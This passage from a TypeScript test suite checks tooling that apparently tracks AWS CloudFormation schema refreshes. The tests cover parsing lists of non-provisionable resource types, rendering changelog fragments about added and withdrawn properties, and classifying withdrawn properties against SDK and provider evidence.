        'export const NON_PROVISIONABLE_TYPES: ReadonlySet<string> = new Set([\n]);\n'
      )
    ).toThrow(/parsed to zero types/);
  });

  it('reads SDK_PROVIDER_NON_PROVISIONABLE_TYPES exactly as the runtime holds it, and refuses an unreadable or empty set (#3871)', async () => {
    const { SDK_PROVIDER_NON_PROVISIONABLE_TYPES } = await import(
      '../../../src/provisioning/unsupported-types.js'
    );
    const parsed = parseSdkNonProvisionableTypes(
      readFileSync(join(REPO_ROOT, 'src/provisioning/unsupported-types.ts'), 'utf-8')
    );
    expect([...parsed].sort()).toEqual([...SDK_PROVIDER_NON_PROVISIONABLE_TYPES].sort());
    expect(parsed.size).toBeGreaterThanOrEqual(15);
    expect(() => parseSdkNonProvisionableTypes('export const OTHER = 1;\n')).toThrow(
      /could not read SDK_PROVIDER_NON_PROVISIONABLE_TYPES/
    );
    expect(() =>
      parseSdkNonProvisionableTypes(
        'export const SDK_PROVIDER_NON_PROVISIONABLE_TYPES: ReadonlySet<string> = new Set([\n]);\n'
      )
    ).toThrow(/parsed to zero types/);
    expect([
      ...parseSdkNonProvisionableTypes(
        "export const SDK_PROVIDER_NON_PROVISIONABLE_TYPES: ReadonlySet<string> = new Set([\n  'AWS::Example::One',\n  // not 'AWS::Example::Commented'\n]);\n"
      ),
    ]).toEqual(['AWS::Example::One']);
  });

  it('loadNoCloudControlHandlerTypes unions the Tier 3 set with the registered NON_PROVISIONABLE types (#3871)', () => {
    const types = loadNoCloudControlHandlerTypes();
    expect(types.has('AWS::AppMesh::Mesh')).toBe(true);
    expect(types.has('AWS::SQS::QueuePolicy')).toBe(true);
    expect(types.has('AWS::DynamoDB::Table')).toBe(false);
  });
});

describe('renderChangelogFragment', () => {
  const exemptTypes = new Set(['AWS::Scheduler::Schedule']);

  it('records a REMOVAL-only cycle, which ships a delta of its own', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [],
      exemptTypes,
      sdkUnwiredRemoved: [
        { resourceType: 'AWS::DynamoDB::Table', properties: ['OldThing'], retainsOtherDrops: true },
      ],
    })!;
    expect(fragment).toMatch(/^- \*\*AWS withdrew 1 writable property/);
    expect(fragment).toContain('`AWS::DynamoDB::Table`: `OldThing`');
    expect(fragment).toContain('UNRECOGNIZED property');
    expect(fragment).not.toContain('no SDK provider writes');
    expect(fragment).not.toContain('createOnlyDrops');
  });

  it('says whether the type keeps auto-routing after the withdrawal', () => {
    const keeps = renderChangelogFragment({
      writableAdded: [],
      exemptTypes,
      sdkUnwiredRemoved: [
        { resourceType: 'AWS::DynamoDB::Table', properties: ['OldThing'], retainsOtherDrops: true },
      ],
    })!;
    expect(keeps).toContain('still carries another actionable drop');
    expect(keeps).toContain('a resource whose template sets one keeps taking the Cloud Control route');
    expect(keeps).not.toContain('takes the SDK path');

    const returns = renderChangelogFragment({
      writableAdded: [],
      exemptTypes,
      sdkUnwiredRemoved: [
        { resourceType: 'AWS::SQS::Queue', properties: ['OldThing'], retainsOtherDrops: false },
      ],
    })!;
    expect(returns).toContain('no actionable drop left');
    expect(returns).toContain('a NEW resource of that type takes the SDK path');
    expect(returns).toContain("stays on Cloud Control");
    expect(returns).not.toContain('still carries another actionable drop');
  });

  it('drops the sticky claim for a type the exemption table lets return', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [],
      exemptTypes: new Set(['AWS::SNS::Topic']),
      sdkUnwiredRemoved: [
        { resourceType: 'AWS::SNS::Topic', properties: ['OldThing'], retainsOtherDrops: false },
      ],
    })!;
    expect(fragment).toContain('returns to its SDK provider on the next mutating deploy');
    expect(fragment).not.toContain('stays on Cloud Control');
  });

  it('says a REFUSED type never took the route its remaining drop suggests', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [],
      exemptTypes,
      unroutableTypes: new Set(['AWS::FSx::FileSystem']),
      sdkUnwiredRemoved: [
        { resourceType: 'AWS::FSx::FileSystem', properties: ['OldThing'], retainsOtherDrops: true },
      ],
    })!;
    expect(fragment).toContain('REFUSED at pre-flight there rather than routed');
    expect(fragment).not.toContain('keeps taking the Cloud Control route');
    expect(fragment).not.toContain('takes the SDK path');
  });

  it('tells neither story about a WITHDRAWING type whose routing is unknown', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [],
      exemptTypes,
      unknownRoutingTypes: new Set(['AWS::Mystery::Thing']),
      sdkUnwiredRemoved: [
        { resourceType: 'AWS::Mystery::Thing', properties: ['OldThing'], retainsOtherDrops: true },
      ],
    })!;
    expect(fragment).toContain('does not state what a remaining drop does there');
    expect(fragment).not.toContain('keeps taking the Cloud Control route');
    expect(fragment).not.toContain('REFUSED at pre-flight there');
  });

  it('says the pre-flight REFUSAL goes away when a refused type loses its last drop', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [],
      exemptTypes,
      unroutableTypes: new Set(['AWS::Logs::LogGroup']),
      sdkUnwiredRemoved: [
        {
          resourceType: 'AWS::Logs::LogGroup',
          properties: ['ResourcePolicyDocument'],
          retainsOtherDrops: false,
        },
      ],
    })!;
    expect(fragment).toContain('the pre-flight REFUSAL goes with the withdrawn key');
    expect(fragment).toContain('now deploys on the SDK path');
    expect(fragment).not.toContain('properties it still carries are REFUSED');
  });

  it('fits the cap with every bucket populated, and says what it omitted', () => {
    const added = (t: string) => ({ resourceType: t, properties: ['P'], createOnly: [] });
    const gone = (t: string, keep: boolean) => ({
      resourceType: t,
      properties: ['P'],
      retainsOtherDrops: keep,
    });
    const fragment = renderChangelogFragment({
      writableAdded: [added('AWS::A::Routed'), added('AWS::B::Unroutable'), added('AWS::C::Unknown')],
      exemptTypes: new Set(['AWS::G::Exempt']),
      unroutableTypes: new Set([
        'AWS::B::Unroutable',
        'AWS::E::UnroutableKeep',
        'AWS::F::UnroutableClear',
      ]),
      unknownRoutingTypes: new Set(['AWS::C::Unknown', 'AWS::I::UnknownRm']),
      sdkUnwiredRemoved: [
        gone('AWS::D::Still', true),
        gone('AWS::G::Exempt', false),
        gone('AWS::H::Sticky', false),
        gone('AWS::E::UnroutableKeep', true),
        gone('AWS::F::UnroutableClear', false),
        gone('AWS::I::UnknownRm', true),
      ],
    })!;
    expect(fragment.trimEnd().length).toBeLessThanOrEqual(CHANGELOG_ENTRY_LIMIT);
    expect(fragment).toMatch(/\d+ further notes? omitted to fit the entry cap/);
    expect(fragment).toContain('the pre-flight REFUSAL goes with the withdrawn key');
    expect(fragment, 'an absence outlived a consequence').not.toContain('createOnlyDrops');
    expect(fragment, 'the addition half was wiped').toContain('ONE-WAY');
    expect(fragment, 'the withdrawal half was wiped').toContain(
      'still carries another actionable drop'
    );
    expect(fragment.startsWith('- **')).toBe(true);
    expect(fragment.slice(0, fragment.indexOf('**', 4))).toContain('as unrecognized');
  });

  it('keeps the withdrawal CONSEQUENCE when the trim fires', () => {
    const fragment = renderChangelogFragment({
      writableAdded: Array.from({ length: 30 }, (_, i) => ({
        resourceType: `AWS::Service${i}::LongishResourceTypeName`,
        properties: [`SomeReasonablyLongPropertyName${i}`],
        createOnly: [`SomeReasonablyLongPropertyName${i}`],
      })),
      exemptTypes,
      sdkUnwiredRemoved: Array.from({ length: 30 }, (_, i) => ({
        resourceType: `AWS::Other${i}::LongishResourceTypeName`,
        properties: [`WithdrawnLongPropertyName${i}`],
        retainsOtherDrops: i % 2 === 0,
      })),
    })!;
    expect(fragment.trimEnd().length).toBeLessThanOrEqual(CHANGELOG_ENTRY_LIMIT);
    expect(fragment.slice(0, fragment.indexOf('**', 4))).toContain('as unrecognized');
    expect(fragment).toContain('UNRECOGNIZED property');
  });

  it('carries both halves in one entry when a cycle adds and withdraws', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::DynamoDB::Table', properties: ['NewThing'], createOnly: [] },
      ],
      exemptTypes,
      sdkUnwiredRemoved: [
        { resourceType: 'AWS::SQS::Queue', properties: ['OldThing'], retainsOtherDrops: false },
      ],
    })!;
    expect(fragment).toMatch(/^- \*\*The __CYCLE__ schema refresh adds 1 writable property and withdraws 1 writable property/);
    expect(fragment).toContain('added: `AWS::DynamoDB::Table`: `NewThing`');
    expect(fragment).toContain('withdrawn: `AWS::SQS::Queue`: `OldThing`');
    expect(fragment).toContain('auto-route sends a resource');
    expect(fragment).toContain('UNRECOGNIZED property');
  });

  it('keeps a wide BOTH-halves cycle under the cap by dropping explanation, not consequence', () => {
    const fragment = renderChangelogFragment({
      writableAdded: Array.from({ length: 30 }, (_, i) => ({
        resourceType: `AWS::Service${i}::LongishResourceTypeName`,
        properties: [`SomeReasonablyLongPropertyName${i}`],
        createOnly: [`SomeReasonablyLongPropertyName${i}`],
      })),
      exemptTypes,
      sdkUnwiredRemoved: Array.from({ length: 30 }, (_, i) => ({
        resourceType: `AWS::Other${i}::LongishResourceTypeName`,
        properties: [`WithdrawnLongPropertyName${i}`],
        retainsOtherDrops: i % 2 === 0,
      })),
    })!;
    expect(fragment.trimEnd().length).toBeLessThanOrEqual(CHANGELOG_ENTRY_LIMIT);
    expect(fragment).toContain('30 across 30 resource types');
    expect(fragment).toContain('of the withdrawing types');
    expect(fragment).not.toContain('`AWS::Service0::LongishResourceTypeName`: ');
    expect(fragment).not.toMatch(/ {2}/);
  });

  it('renders nothing when AWS added no writable property', () => {
    expect(renderChangelogFragment({ writableAdded: [], exemptTypes })).toBeNull();
  });

  it('names each type and property, and leaves the PR number to be substituted', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::DynamoDB::Table', properties: ['VectorIndexes'], createOnly: [] },
      ],
      exemptTypes,
    })!;
    expect(fragment.startsWith('- **')).toBe(true);
    expect(fragment).toContain('`AWS::DynamoDB::Table`: `VectorIndexes`');
    expect(fragment).toContain(`[#${PR_NUMBER_PLACEHOLDER}]`);
    const headline = fragment.slice(4, fragment.indexOf('**', 4));
    expect(headline).toContain(CYCLE_PLACEHOLDER);
    expect(fragment.split('\n').filter((l) => l.startsWith('- '))).toHaveLength(1);
    expect(fragment.toLowerCase()).not.toContain('recently implemented');
    expect(fragment).not.toContain('could not read the routing declaration');
    expect(fragment).not.toContain('cannot take that route');
    expect(fragment).toContain('no SDK provider writes it yet');
  });

  it('states the ONE-WAY pin only for a type that is not sticky-exempt', () => {
    const pinned = renderChangelogFragment({
      writableAdded: [{ resourceType: 'AWS::DynamoDB::Table', properties: ['P'], createOnly: [] }],
      exemptTypes,
    })!;
    expect(pinned).toContain('ONE-WAY');
    expect(pinned).toContain('`AWS::DynamoDB::Table`');

    const exempt = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::Scheduler::Schedule', properties: ['P'], createOnly: [] },
      ],
      exemptTypes,
    })!;
    expect(exempt).not.toContain('ONE-WAY');
  });

  it('splits a mixed batch so only the non-exempt types carry the pin sentence', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::Scheduler::Schedule', properties: ['A'], createOnly: [] },
        { resourceType: 'AWS::DynamoDB::Table', properties: ['B'], createOnly: [] },
      ],
      exemptTypes,
    })!;
    const pinSentence = fragment.slice(fragment.indexOf('not in `STICKY_CC_MIGRATION_EXEMPT`') - 60);
    expect(pinSentence).toContain('`AWS::DynamoDB::Table`');
    expect(pinSentence).not.toContain('`AWS::Scheduler::Schedule`');
    expect(fragment).toContain('`AWS::Scheduler::Schedule`: `A`');
  });

  it('says the narrowing is unchanged only when nothing added is create-only', () => {
    const plain = renderChangelogFragment({
      writableAdded: [{ resourceType: 'AWS::DynamoDB::Table', properties: ['P'], createOnly: [] }],
      exemptTypes,
    })!;
    expect(plain).toContain('`createOnlyDrops` and the record narrowing\nare unchanged'.replace('\n', ' '));

    const createOnly = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::DynamoDB::Table', properties: ['P'], createOnly: ['P'] },
      ],
      exemptTypes,
    })!;
    expect(createOnly).toContain('create-only');
    expect(createOnly).toContain('`createOnlyDrops`');
    expect(createOnly).not.toContain('marks none of them create-only');
  });

  it('never claims the capture settles nested create-only paths', () => {
    for (const createOnly of [[], ['P']]) {
      const fragment = renderChangelogFragment({
        writableAdded: [{ resourceType: 'AWS::DynamoDB::Table', properties: ['P'], createOnly }],
        exemptTypes,
      })!;
      expect(fragment).toContain('top-level-only');
      expect(fragment).toContain('nested create-only path');
    }
  });

  it('collapses the per-type list rather than rendering a fragment the size fence rejects', () => {
    const writableAdded = Array.from({ length: 40 }, (_, i) => ({
      resourceType: `AWS::Service${i}::LongishResourceTypeName`,
      properties: [`SomeReasonablyLongPropertyName${i}`, `AnotherLongPropertyName${i}`],
      createOnly: [],
    }));
    const fragment = renderChangelogFragment({ writableAdded, exemptTypes })!;
    expect(fragment.trimEnd().length).toBeLessThanOrEqual(CHANGELOG_ENTRY_LIMIT);
    expect(fragment).toContain('80 across 40 resource types');
    expect(fragment).not.toContain('`AWS::Service0::LongishResourceTypeName`: ');
    expect(fragment).toContain('ONE-WAY');
    expect(fragment).toContain('top-level-only');
  });

  it('gives two cycles on ONE open PR different uniqueness keys', () => {
    const render = (properties: string[]) =>
      renderChangelogFragment({
        writableAdded: [{ resourceType: 'AWS::DynamoDB::Table', properties, createOnly: [] }],
        exemptTypes,
      })!;
    const keyOf = (fragment: string, cycle: string) => {
      const substituted = fragment
        .replaceAll(PR_NUMBER_PLACEHOLDER, '3167')
        .replaceAll(CYCLE_PLACEHOLDER, cycle);
      return substituted.slice(4, substituted.indexOf('**', 4));
    };
    const monday = keyOf(render(['First']), '2026-09-15');
    const tuesday = keyOf(render(['Second']), '2026-09-16');
    expect(monday).not.toBe(tuesday);
    // This key extraction does not mask backtick spans as the real fence does, so the headline
    // must have none.
    expect(monday, 'the headline gained a code span; the key computed here is no longer the fence’s').not.toContain('`');
    expect(monday.replace('2026-09-15', 'X')).toBe(tuesday.replace('2026-09-16', 'X'));
  });

  it('tells neither story about a type whose routing could not be established', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [{ resourceType: 'AWS::Mystery::Thing', properties: ['P'], createOnly: [] }],
      exemptTypes,
      unknownRoutingTypes: new Set(['AWS::Mystery::Thing']),
    })!;
    expect(fragment).toContain('could not read the routing declaration');
    expect(fragment).toContain('`AWS::Mystery::Thing`');
    expect(fragment).not.toContain('auto-route');
    expect(fragment).not.toContain('REFUSED at pre-flight');
    expect(fragment).not.toContain('ONE-WAY');
  });

  it('keeps an unknown type out of the routed list while still counting it', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::Mystery::Thing', properties: ['P'], createOnly: [] },
        { resourceType: 'AWS::DynamoDB::Table', properties: ['Q'], createOnly: [] },
      ],
      exemptTypes,
      unknownRoutingTypes: new Set(['AWS::Mystery::Thing']),
    })!;
    expect(fragment).toMatch(/^- \*\*AWS published 2 writable properties/);
    expect(fragment).toContain('`AWS::Mystery::Thing`: `P`');
    const routedEnd = fragment.indexOf('no SDK provider writes');
    const routed = fragment.slice(fragment.lastIndexOf('On `', routedEnd), routedEnd);
    expect(routed).toContain('`AWS::DynamoDB::Table`');
    expect(routed).not.toContain('`AWS::Mystery::Thing`');
    const pinEnd = fragment.indexOf('not in `STICKY_CC_MIGRATION_EXEMPT`');
    expect(fragment.slice(fragment.lastIndexOf('. ', pinEnd) + 2, pinEnd)).not.toContain(
      '`AWS::Mystery::Thing`'
    );
  });

  it('collapses a wide UNKNOWN list like the others', () => {
    const writableAdded = Array.from({ length: 40 }, (_, i) => ({
      resourceType: `AWS::Service${i}::LongishResourceTypeName`,
      properties: [`SomeReasonablyLongPropertyName${i}`],
      createOnly: [],
    }));
    const fragment = renderChangelogFragment({
      writableAdded,
      exemptTypes,
      unknownRoutingTypes: new Set(writableAdded.map((e) => e.resourceType)),
    })!;
    expect(fragment.trimEnd().length).toBeLessThanOrEqual(CHANGELOG_ENTRY_LIMIT);
    expect(fragment).toContain('40 of those types');
    expect(fragment).not.toContain('`AWS::Service0::LongishResourceTypeName`: ');
  });

  it('renders a cycle whose every type is unroutable', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [{ resourceType: 'AWS::FSx::FileSystem', properties: ['P'], createOnly: [] }],
      exemptTypes,
      unroutableTypes: new Set(['AWS::FSx::FileSystem']),
    })!;
    expect(fragment).toContain('REFUSED at pre-flight');
    expect(fragment).not.toContain('no SDK provider writes');
    expect(fragment).not.toContain('ONE-WAY');
    expect(fragment).not.toMatch(/On\s*,/);
  });

  it('tells a REFUSED type from a routed one', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::FSx::FileSystem', properties: ['P'], createOnly: [] },
        { resourceType: 'AWS::DynamoDB::Table', properties: ['Q'], createOnly: [] },
      ],
      exemptTypes,
      unroutableTypes: new Set(['AWS::FSx::FileSystem']),
    })!;
    const refusal = fragment.slice(fragment.indexOf('cannot take that route') - 40);
    expect(refusal).toContain('`AWS::FSx::FileSystem`');
    expect(refusal).toContain('REFUSED at pre-flight');
    expect(fragment).toContain('no SDK provider writes it yet');
    // Slice only the sentence's type list: a fixed-length slice reaches the headline, which names
    // every type.
    const routedEnd = fragment.indexOf('no SDK provider writes');
    const routed = fragment.slice(fragment.lastIndexOf('On `', routedEnd), routedEnd);
    expect(routed).toContain('`AWS::DynamoDB::Table`');
    expect(routed).not.toContain('`AWS::FSx::FileSystem`');
    const pinEnd = fragment.indexOf('not in `STICKY_CC_MIGRATION_EXEMPT`');
    const pin = fragment.slice(fragment.lastIndexOf('. ', pinEnd) + 2, pinEnd);
    expect(pin).not.toContain('`AWS::FSx::FileSystem`');
    expect(pin).toContain('`AWS::DynamoDB::Table`');
  });

  it('writes NO sentence about a property the provider already declares handled', () => {
    const declared = new Map([['AWS::DynamoDB::Table', new Set(['AlreadyWired'])]]);
    const fragment = renderChangelogFragment({
      writableAdded: [
        {
          resourceType: 'AWS::DynamoDB::Table',
          properties: ['AlreadyWired', 'Fresh'],
          createOnly: [],
        },
      ],
      exemptTypes,
      declared,
    })!;
    expect(fragment).toContain('`Fresh`');
    expect(fragment).not.toContain('AlreadyWired');
    expect(fragment).toMatch(/^- \*\*AWS published 1 writable property/);
  });

  it('renders nothing when every addition is already declared handled', () => {
    expect(
      renderChangelogFragment({
        writableAdded: [
          { resourceType: 'AWS::DynamoDB::Table', properties: ['AlreadyWired'], createOnly: [] },
        ],
        exemptTypes,
        declared: new Map([['AWS::DynamoDB::Table', new Set(['AlreadyWired'])]]),
      })
    ).toBeNull();
  });

  it('collapses the create-only list too', () => {
    const writableAdded = Array.from({ length: 30 }, (_, i) => ({
      resourceType: `AWS::Service${i}::LongishResourceTypeName`,
      properties: [`SomeReasonablyLongPropertyName${i}`],
      createOnly: [`SomeReasonablyLongPropertyName${i}`],
    }));
    const fragment = renderChangelogFragment({ writableAdded, exemptTypes })!;
    expect(fragment.trimEnd().length).toBeLessThanOrEqual(CHANGELOG_ENTRY_LIMIT);
    expect(fragment).toContain('30 of the added properties create-only');
    expect(fragment).toContain('30 of those types');
  });

  it('renders a fragment the ASSEMBLER accepts, over the real registry', () => {
    const fragment = renderChangelogFragment({
      writableAdded: [
        { resourceType: 'AWS::DynamoDB::Table', properties: ['VectorIndexes'], createOnly: [] },
        {
          resourceType: 'AWS::DynamoDB::GlobalTable',
          properties: ['VectorIndexes'],
          createOnly: [],
        },
      ],
      exemptTypes: parseStickyCcMigrationExempt(
        readFileSync(join(REPO_ROOT, 'src', 'provisioning', 'provider-registry', 'sticky-exempt.ts'), 'utf-8')
      ),
    })!;
    expect(fragment.trimEnd().length).toBeLessThanOrEqual(CHANGELOG_ENTRY_LIMIT);
    expect(fragment).toContain('ONE-WAY');
    expect(fragment).toContain('`AWS::DynamoDB::GlobalTable`: `VectorIndexes`');

    const substituted = fragment
      .replaceAll(PR_NUMBER_PLACEHOLDER, '3167')
      .replaceAll(CYCLE_PLACEHOLDER, '2026-09-15');
    expect(substituted).not.toContain('__');
    const workflow = readFileSync(
      join(REPO_ROOT, '.github', 'workflows', 'cfn-schema-refresh.yml'),
      'utf8'
    );
    const entryExpr = /entry="?(changelog\.d\/entries\/\S+?\.md)"?/.exec(workflow);
    expect(entryExpr, "the workflow's fragment path expression is gone").not.toBeNull();
    const entryPath = entryExpr![1]!
      .replace('${cycle}', '2026-09-15')
      .replace('${PR_NUMBER}', '3167');
    expect(entryPath, 'the entry path still holds an unsubstituted shell variable').not.toContain(
      '$'
    );

    const root = mkdtempSync(join(tmpdir(), 'cdkd-fragment-'));
    try {
      mkdirSync(join(root, 'changelog.d', 'entries'), { recursive: true });
      writeFileSync(join(root, 'changelog.d', '_header.md'), '# header\n');
      writeFileSync(join(root, entryPath), substituted);
      const entries = readEntries(root);
      expect(entries).toHaveLength(1);
      expect(entries[0]!.issue).toBe(3167);
      expect(entries[0]!.date).toBe('2026-09-15');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe('renderUmbrellaDocument', () => {
  const FINISHED = `
export const PROPERTY_COVERAGE = new Map([
  ['AWS::S3::Bucket', {
    handled: new Set(['BucketName']),
    sdkUnwired: new Map<string, string>([]),
  }],
]);
`;
  const REMAINING = `
export const PROPERTY_COVERAGE = new Map([
  ['AWS::S3::Bucket', {
    handled: new Set(['BucketName']),
    sdkUnwired: new Map<string, string>([['ObjectLockConfiguration', 'not yet implemented by cdkd']]),
  }],
]);
`;

  it('says so when nothing is left, instead of emitting nothing', () => {
    expect(renderUmbrellaChecklist(FINISHED)).toEqual([]);
    expect(renderUmbrellaDocument(FINISHED)).toBe(UMBRELLA_EMPTY_SENTINEL);
  });

  it('leaves out a row with a by-design rationale, which is not remaining work', () => {
    const designed = REMAINING.replace('not yet implemented by cdkd', "'CFn-only'");
    expect(renderUmbrellaDocument(designed)).toContain(UMBRELLA_EMPTY_SENTINEL);
    expect(
      readFileSync(join(process.cwd(), 'scripts/gen-property-coverage.ts'), 'utf8')
    ).toContain(`const NOT_IMPLEMENTED_RATIONALE = '${NOT_IMPLEMENTED_RATIONALE}';`);
  });

  it('emits the rows, and only the rows, when there are some', () => {
    expect(renderUmbrellaDocument(REMAINING)).toBe(
      '- [ ] `AWS::S3::Bucket`: `ObjectLockConfiguration`'
    );
    expect(renderUmbrellaDocument(REMAINING)).not.toContain(UMBRELLA_EMPTY_SENTINEL);
  });
});

const ROUTE53_PROVIDER = 'src/provisioning/providers/route53-provider.ts';
const APIGW_PROVIDER = 'src/provisioning/providers/apigateway-provider.ts';
const NESTED_STACK_PROVIDER = 'src/provisioning/providers/nested-stack-provider.ts';
const SQS_PROVIDER = 'src/provisioning/providers/sqs-queue-provider.ts';
const ASG_PROVIDER = 'src/provisioning/providers/asg-provider.ts';

const EVIDENCE = {
  typedMember: typedSdkMember,
  wires: providerWiresProperty,
  repoRoot: REPO_ROOT,
} as const;

describe('classifyRemovedProperty', () => {
  it('settles the case the feature was built for, and says WHY in the rationale', () => {
    const verdict = classifyRemovedProperty({
      property: 'GeoProximityLocation',
      client: '@aws-sdk/client-route-53',
      providerRelPath: ROUTE53_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    });
    expect(verdict.auto, JSON.stringify(verdict)).toBe(true);
    const rationale = (verdict as { rationale: string }).rationale;
    expect(rationale).toContain('@aws-sdk/client-route-53');
    expect(rationale).toContain('ResourceRecordSet');
    expect(rationale).toMatch(
      /wires it at src\/provisioning\/providers\/route53\/(record-set|read-state)\.ts:\d+/
    );
    expect(rationale).toContain('Written automatically by the schema refresh job');
    expect(rationale).not.toContain('camelCase');
  });

  it('names the lower-initial spelling when that is what the evidence was', () => {
    const verdict = classifyRemovedProperty({
      property: 'StageName',
      client: '@aws-sdk/client-api-gateway',
      providerRelPath: APIGW_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    });
    expect(verdict.auto, JSON.stringify(verdict)).toBe(true);
    expect((verdict as { rationale: string }).rationale).toContain(
      '(under its lower-initial spelling, which several services use)'
    );
    expect((verdict as { rationale: string }).rationale).not.toContain('camelCase');
  });

  it('refuses a rename candidate even when BOTH facts hold', () => {
    const input = {
      property: 'GeoProximityLocation',
      client: '@aws-sdk/client-route-53',
      providerRelPath: ROUTE53_PROVIDER,
      ...EVIDENCE,
    };
    const refused = classifyRemovedProperty({
      ...input,
      renameCandidates: ['GeoProximity', 'GeoProximityLocationV2'],
    });
    expect(refused.auto).toBe(false);
    const reason = (refused as { reason: string }).reason;
    expect(reason).toContain('`GeoProximity`');
    expect(reason).toContain('`GeoProximityLocationV2`');
    expect(reason).toContain('RENAME');
    expect(classifyRemovedProperty({ ...input, renameCandidates: [] }).auto).toBe(true);
  });

  it('refuses when the type\'s own SDK client could not be determined', () => {
    const verdict = classifyRemovedProperty({
      property: 'GeoProximityLocation',
      client: undefined,
      providerRelPath: ROUTE53_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    });
    expect(verdict.auto).toBe(false);
    expect((verdict as { reason: string }).reason).toContain(
      "could not determine this type's own SDK client"
    );
  });

  it('refuses when the client declares no member of the name', () => {
    const verdict = classifyRemovedProperty({
      property: 'CdkdNotAMemberName',
      client: '@aws-sdk/client-route-53',
      providerRelPath: ROUTE53_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    });
    expect(verdict.auto).toBe(false);
    expect((verdict as { reason: string }).reason).toContain(
      '`@aws-sdk/client-route-53` declares no member of this name'
    );
  });

  it('refuses when no template read was found, WITHOUT calling it a cleanup', () => {
    expect(
      typedSdkMember('TemplateURL', '@aws-sdk/client-cloudformation', REPO_ROOT),
      'the SDK no longer declares it, so this case would exercise the THIRD arm'
    ).toBeDefined();
    const verdict = classifyRemovedProperty({
      property: 'TemplateURL',
      client: '@aws-sdk/client-cloudformation',
      providerRelPath: NESTED_STACK_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    });
    expect(verdict.auto).toBe(false);
    const reason = (verdict as { reason: string }).reason;
    expect(reason).toContain('COULD NOT DETERMINE');
    expect(reason, 'the reason no longer says what it failed to find').toContain(
      '`properties[...]` read'
    );
    expect(reason, 'the retired "wires it nowhere" conclusion is back').not.toContain(
      'wires it nowhere'
    );
    expect(reason, 'the retired "cleanup" verdict is back').not.toContain('cleanup');
    expect(reason, 'the retired "changes no behaviour" claim is back').not.toContain(
      'changes no behaviour'
    );
  });

  it('refuses the real property whose wiring the check cannot see', () => {
    // SQS `DelaySeconds` is wired through a lookup table, so no literal
    // `properties['DelaySeconds']` read exists.
    expect(
      typedSdkMember('DelaySeconds', '@aws-sdk/client-sqs', REPO_ROOT),
      'the SDK no longer declares it, so this case would stop at the THIRD arm'
    ).toBeDefined();
    expect(
      providerWiresProperty('DelaySeconds', SQS_PROVIDER, REPO_ROOT),
      'the provider now reads it by literal, so this case no longer shows invisible wiring'
    ).toBe(undefined);
    const verdict = classifyRemovedProperty({
      property: 'DelaySeconds',
      client: '@aws-sdk/client-sqs',
      providerRelPath: SQS_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    });
    expect(verdict.auto, JSON.stringify(verdict)).toBe(false);
    const reason = (verdict as { reason: string }).reason;
    expect(reason).toContain('COULD NOT DETERMINE');
    expect(reason).toContain('AWS::SQS::Queue');
    expect(reason).toContain('DelaySeconds');
  });

  it('refuses a member that only a RESPONSE model declares', () => {
    const verdict = classifyRemovedProperty({
      property: 'MethodResponses',
      client: '@aws-sdk/client-api-gateway',
      providerRelPath: APIGW_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    });
    expect(verdict.auto, JSON.stringify(verdict)).toBe(false);
    expect((verdict as { reason: string }).reason).toContain(
      '`@aws-sdk/client-api-gateway` declares no member of this name'
    );
    expect(
      classifyRemovedProperty({
        property: 'StageName',
        client: '@aws-sdk/client-api-gateway',
        providerRelPath: APIGW_PROVIDER,
        renameCandidates: [],
        ...EVIDENCE,
      }).auto
    ).toBe(true);
  });

  it('refuses a rename split across two cycles, seen only in the CURRENT schema', () => {
    const input = {
      property: 'GeoProximityLocation',
      client: '@aws-sdk/client-route-53',
      providerRelPath: ROUTE53_PROVIDER,
      renameCandidates: [],
      ...EVIDENCE,
    };
    expect(classifyRemovedProperty(input).auto).toBe(true);
    const refused = classifyRemovedProperty({
      ...input,
      schemaRenameCandidates: ['GeoProximity'],
    });
    expect(refused.auto, JSON.stringify(refused)).toBe(false);
    const reason = (refused as { reason: string }).reason;
    expect(reason).toContain('`GeoProximity`');
    expect(reason).toContain('RENAME');
    expect(reason, 'the reason still claims THIS refresh added the pair').not.toContain(
      'this refresh also ADDED'
    );
    expect(reason).toContain('on the same type');
  });
});

describe('writeAutoTolerated', () => {
  beforeAll(async () => {
    await loadEvidenceDeps();
  });

  it('declares every runtime export in the .d.mts, and nothing else', () => {
    const mjs = readFileSync(join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs'), 'utf8');
    const dmts = readFileSync(join(REPO_ROOT, 'scripts/diagnose-schema-refresh.d.mts'), 'utf8');
    const names = (src: string, re: RegExp): string[] =>
      [...src.matchAll(re)].map((m) => m[1]!).sort();

    const exported = names(mjs, /^export (?:const|function|async function|class) (\w+)/gm);
    // `async function` is left out of the declared pattern because TS forbids `declare async
    // function`.
    const declared = names(dmts, /^export declare (?:const|function|class) (\w+)/gm);
    expect(exported).toEqual(declared);
    expect(exported.length).toBeGreaterThan(20);
  });

  it('declares every bucket classifyArgs actually returns', () => {
    const dmts = readFileSync(join(REPO_ROOT, 'scripts/diagnose-schema-refresh.d.mts'), 'utf8');
    // Use `[^}]*`: a lazy `[\s\S]*?` can run into a later type's members.
    const block = /export declare function classifyArgs\([^)]*\): \{([^}]*)\n\};/.exec(dmts);
    expect(block, 'classifyArgs is no longer declared as an inline object return').not.toBeNull();
    const declared = [...block![1]!.matchAll(/^\s{2}(\w+)\??:/gm)].map((m) => m[1]!).sort();
